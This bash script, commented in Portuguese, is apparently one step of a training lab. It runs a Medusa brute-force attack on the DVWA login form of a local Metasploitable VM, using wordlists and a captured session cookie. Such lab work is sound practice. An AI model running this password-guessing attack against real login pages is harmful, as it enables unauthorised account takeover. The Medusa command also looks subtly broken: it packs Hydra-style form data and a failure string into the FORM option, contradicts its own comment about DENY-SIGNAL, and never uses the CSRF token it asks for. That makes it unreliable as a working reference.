#!/bin/bash
# =====================================================================
# 03_bruteforce_dvwa.sh
# Etapa 3 - Força bruta no formulário de login do DVWA (HTTP)
# Ferramenta: Medusa (módulo web-form)
# Pré-requisito: DVWA rodando na Metasploitable 2 (ou em outra VM),
# com o nível de segurança (DVWA Security) em "low".
# =====================================================================

ALVO="192.168.56.102"
USUARIOS="../listas_palavras/usuarios.txt"
SENHAS="../listas_palavras/senhas.txt"

echo "[*] Antes de executar, obtenha o valor do cookie PHPSESSID e do token"
echo "    CSRF (campo 'user_token') acessando http://$ALVO/dvwa/login.php"
echo "    e ajuste a variável PHPSESSID abaixo."

PHPSESSID="COLOQUE_AQUI_O_COOKIE_CAPTURADO"

# -h : host alvo
# -U / -P : lista de palavrass de usuário e senha
# -M web-form : módulo de formulário web do Medusa
# -m : parâmetros do módulo (ver medusa -M web-form -q)
#   FORM        -> caminho do formulário de login
#   DENY-SIGNAL -> texto que aparece quando o login falha
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M web-form \
  -m FORM:"/dvwa/login.php:username=&password=&Login=Login:F=Login failed" \
  -m COOKIE:"PHPSESSID=$PHPSESSID" \
  -t 3

echo "[*] Ataque finalizado. Procure por linhas sem o texto de falha definido em F="
